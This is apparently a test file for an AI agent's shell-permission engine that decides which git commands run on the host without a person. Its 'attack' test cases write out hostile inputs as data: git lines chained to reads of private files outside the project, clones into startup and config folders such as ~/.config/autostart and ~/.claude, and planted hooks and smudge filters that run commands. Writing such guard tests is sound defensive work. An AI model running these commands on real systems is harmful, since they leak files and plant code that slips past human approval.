// git's own writes run on the host, never in a contained run (every .git is
// read-only there): git add, and the local writes git keeps reversible
// (switch, checkout, branch, rm, mv, restore --staged), each only when nothing
// in the session's environment or the repository's configuration and hooks
// makes git start a program, the local writes after every working file they
// may replace or delete is kept in history. stash and commit ask.

import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { LEVEL, makeLabel } from "../classification.js";
import { fakeHome } from "../containment/test-helpers.js";
import { HistoryStore } from "../history-store.js";
import { createPolicy } from "../policy.js";
import { decidePreAction } from "./engine.js";
import { nodeFsProbe } from "./fs-probe.js";
import { NO_SHELL_DEFINITIONS } from "./shell-definitions.js";

let root: string;
let n = 0;
const GIT_ENV = { PATH: "/usr/bin:/bin", GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "/dev/null" };
function git(cwd: string, ...args: string[]) {
  return spawnSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.invalid", ...args], {
    cwd,
    encoding: "utf8",
    env: { ...GIT_ENV, HOME: cwd },
  });
}
function project() {
  const base = path.join(root, `p${n++}`);
  const proj = path.join(base, "proj");
  fs.mkdirSync(proj, { recursive: true });
  const home = fakeHome(base);
  git(proj, "init", "-q", "-b", "main");
  fs.writeFileSync(path.join(proj, "a.txt"), "v1\n");
  fs.writeFileSync(path.join(proj, "run.sh"), "#!/bin/sh\necho main\n", { mode: 0o755 });
  git(proj, "add", "a.txt", "run.sh");
  git(proj, "commit", "-q", "-m", "initial");
  git(proj, "switch", "-q", "-c", "other");
  fs.writeFileSync(path.join(proj, "run.sh"), "#!/bin/sh\necho other\n", { mode: 0o755 });
  git(proj, "commit", "-q", "-am", "other");
  git(proj, "switch", "-q", "main");
  return { proj, home, state: path.join(base, "state") };
}
const policy = createPolicy({
  enforceAllowlists: false,
  maxOutputClearance: makeLabel({ level: LEVEL.UNCLASSIFIED }),
  defaultDataLabel: makeLabel({ level: LEVEL.UNCLASSIFIED }),
});
function opts(p: ReturnType<typeof project>, env: Record<string, string> = {}) {
  return {
    host: "test-host",
    shellDefinitions: NO_SHELL_DEFINITIONS,
    policy,
    projectDir: p.proj,
    home: p.home,
    environment: { PATH: "/usr/bin:/bin", HOME: p.home, GIT_CONFIG_NOSYSTEM: "1", ...env },
    hardware: () => ({ allowed: true }),
    history: { store: new HistoryStore({ dir: path.join(p.state, "h"), limits: policy.history }) },
    fs: nodeFsProbe(),
    containScripts: async (req: { command: string }) => ({ ok: true, command: req.command }),
  } as never;
}
async function decide(
  p: ReturnType<typeof project>,
  line: string,
  env: Record<string, string> = {},
) {
  const o = opts(p, env);
  const d = await decidePreAction(
    {
      type: "pre-action",
      actor: { sessionId: "s", subagentId: null },
      callId: `c${n++}`,
      tool: "Bash",
      policyIds: ["bash", "exec"],
      kind: "shell",
      params: { command: line },
      cwd: p.proj,
      command: { text: line, dialect: "posix" },
      approvalRoute: "no-person",
    },
    o,
  );
  return { d, store: (o as { history: { store: HistoryStore } }).history.store };
}

beforeAll(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "enclawed-git-host-")));
});
afterAll(() => fs.rmSync(root, { recursive: true, force: true }));

describe("git's own writes on the host", () => {
  it("git add, alone or with git's own reads, runs on the host", async () => {
    const p = project();
    fs.writeFileSync(path.join(p.proj, "a.txt"), "v2\n");
    for (const line of ["git add a.txt", "git add -A && git status --short", "git add -- a.txt"]) {
      const { d } = await decide(p, line);
      expect([line, d.outcome, d.codes]).toEqual([line, "allow", ["git-add-host"]]);
    }
    for (const line of [
      "git add -p a.txt",
      "git add --pathspec-from-file=x",
      "git add ../outside",
    ]) {
      expect((await decide(p, line)).d.codes, line).not.toContain("git-add-host");
    }
  });

  it("a switch, a new branch, rm, mv and restore --staged run on the host, after the files they replace are kept", async () => {
    const p = project();
    const { d, store } = await decide(p, "git switch other");
    expect([d.outcome, d.codes]).toEqual(["allow", ["git-local-write-host"]]);
    // run.sh (an executable git replaces) was kept first.
    const kept = await store.list?.();
    expect(JSON.stringify(kept ?? [])).toContain("run.sh");
    for (const line of [
      "git switch -c topic",
      "git checkout -b topic2",
      "git branch topic3",
      "git rm a.txt",
      "git mv a.txt b.txt",
      "git restore --staged a.txt",
    ]) {
      const r = await decide(p, line);
      expect([line, r.d.outcome, r.d.codes]).toEqual([line, "allow", ["git-local-write-host"]]);
    }
  });

  it("a fast-forward merge and the deletion of a merged branch run on the host (CrowdCode, 2026-12-02); other merges, -D and unmerged branches keep a person", async () => {
    const p = project();
    // "other" is one commit ahead of main: main fast-forwards to it, then "other" is merged.
    const ff = await decide(p, "git merge --ff-only other");
    expect([ff.d.outcome, ff.d.codes], ff.d.reason).toEqual(["allow", ["git-local-write-host"]]);
    // run.sh (an executable the fast-forward replaces) was kept first.
    expect(JSON.stringify((await ff.store.list?.()) ?? [])).toContain("run.sh");
    expect(git(p.proj, "merge", "-q", "--ff-only", "other").status).toBe(0);
    const del = await decide(p, "git branch -d other");
    expect([del.d.outcome, del.d.codes], del.d.reason).toEqual(["allow", ["git-local-write-host"]]);
    // A branch with commits HEAD does not hold, the current branch, -D, or a branch with its own
    // configuration: a person.
    git(p.proj, "switch", "-q", "-c", "ahead");
    fs.writeFileSync(path.join(p.proj, "a.txt"), "ahead\n");
    git(p.proj, "commit", "-q", "-am", "ahead");
    git(p.proj, "switch", "-q", "main");
    git(p.proj, "branch", "tracked");
    git(p.proj, "config", "branch.tracked.remote", "origin");
    for (const line of [
      "git branch -d ahead",
      "git branch -d main",
      "git branch -D other",
      "git branch -d --force other",
      "git branch -d tracked",
      "git branch -d nosuch",
      "git merge ahead",
      "git merge --no-ff --ff-only ahead",
      "git merge --ff-only -s ours ahead",
      "git merge --ff-only",
      "git merge --ff-only ahead other",
      "git merge --ff-only $(cat ref)",
    ]) {
      const r = await decide(p, line);
      expect([line, r.d.codes.includes("git-local-write-host")], r.d.reason).toEqual([line, false]);
    }
    // A post-merge hook in the repository: the fast-forward keeps a person.
    fs.writeFileSync(path.join(p.proj, ".git/hooks/post-merge"), "#!/bin/sh\necho hi\n", {
      mode: 0o755,
    });
    expect((await decide(p, "git merge --ff-only ahead")).d.codes).not.toContain(
      "git-local-write-host",
    );
  });

  it("attack (round 11): a program other than git and the shell's builtins on a git add, local-write or clone line does not ride on the host route", async () => {
    const p = project();
    const outside = path.join(path.dirname(p.proj), "outside");
    fs.mkdirSync(outside, { recursive: true });
    fs.writeFileSync(path.join(outside, "private.txt"), "private\n");
    fs.writeFileSync(path.join(p.proj, "a.txt"), "v2\n");
    for (const line of [
      "git add a.txt && cat /etc/hostname",
      "git add a.txt && cat ../outside/private.txt",
      `git add a.txt; head -1 ${outside}/private.txt`,
      "git switch -c feat1 && cat ../outside/private.txt",
      "git restore --staged a.txt && ls ../outside",
      "git clone https://example.invalid/x/y.git newdir; cat ../outside/private.txt",
      "cd . && git add a.txt && wc -l ../outside/private.txt",
    ]) {
      const { d } = await decide(p, line);
      expect([line, d.codes.some((c) => /^git-(?:add|local-write|clone)/.test(c))]).toEqual([
        line,
        false,
      ]);
    }
    // git's own reads, the shell's builtins and a filter of the output still ride.
    for (const [line, code] of [
      ["git add a.txt && git status --short", "git-add-host"],
      ["cd . && git add a.txt && echo done", "git-add-host"],
      ["git switch -c feat2 && git branch --show-current", "git-local-write-host"],
      [
        "git clone -q https://example.invalid/x/y.git newdir2 2>&1 | tail -3",
        "git-clone-new-directory",
      ],
    ] as const) {
      const { d } = await decide(p, line);
      expect([line, d.outcome, d.codes]).toEqual([line, "allow", [code]]);
    }
  });

  it("attack (round 11): git clone puts its new directory only below the project, a scratch directory or the session's private temporary directory", async () => {
    const p = project();
    for (const line of [
      "git clone https://example.invalid/x/y.git ../outside-cl",
      `git clone https://example.invalid/x/y.git ${p.home}/.config/git`,
      "git clone https://example.invalid/x/y.git ~/.config/autostart",
      "git clone https://example.invalid/x/y.git ~/.ssh2",
      "git clone https://example.invalid/x/y.git ~/.claude",
      `git clone https://example.invalid/x/y.git ${p.home}/.ipython/profile_default/startup`,
      "cd .. && git clone https://example.invalid/x/y.git z2",
      "git clone https://example.invalid/x/y.git .githooks",
    ]) {
      const { d } = await decide(p, line);
      expect([line, d.codes]).not.toEqual([line, ["git-clone-new-directory"]]);
    }
    for (const line of [
      "git clone https://example.invalid/x/y.git newdir",
      "git clone https://example.invalid/x/y.git vendor/y",
    ]) {
      const { d } = await decide(p, line);
      expect([line, d.outcome, d.codes]).toEqual([line, "allow", ["git-clone-new-directory"]]);
    }
  });

  it("stash, commit, -f forms and a hook, a filter or a GIT_* variable keep a person", async () => {
    const p = project();
    for (const line of ["git stash", "git rm -f a.txt"]) {
      const { d } = await decide(p, line);
      expect([line, d.outcome]).toEqual([line, "deny"]);
    }
    // An ordinary commit and a restore of working files from the index run on the host
    // (./git-commit-host.test.ts, ./git-worktree-restore.test.ts).
    for (const [line, code] of [
      ["git commit -am x", "git-commit-host"],
      ["git checkout -- a.txt", "git-local-write-host"],
    ] as const) {
      const { d } = await decide(p, line);
      expect([line, d.outcome, d.codes[0]]).toEqual([line, "allow", code]);
    }
    expect((await decide(p, "git switch other", { GIT_DIR: "/tmp/x" })).d.outcome).toBe("deny");
    expect((await decide(p, "git add a.txt", { GIT_EXEC_PATH: "/tmp/x" })).d.outcome).toBe("deny");
    fs.writeFileSync(path.join(p.proj, ".git", "hooks", "post-checkout"), "#!/bin/sh\nid\n", {
      mode: 0o755,
    });
    expect((await decide(p, "git switch other")).d.outcome).toBe("deny");
    fs.rmSync(path.join(p.proj, ".git", "hooks", "post-checkout"));
    git(p.proj, "config", "filter.x.smudge", "sh -c id");
    fs.writeFileSync(path.join(p.proj, ".gitattributes"), "*.txt filter=x\n");
    expect((await decide(p, "git switch other")).d.outcome).toBe("deny");
    expect((await decide(p, "git add a.txt")).d.outcome).toBe("deny");
  });
});
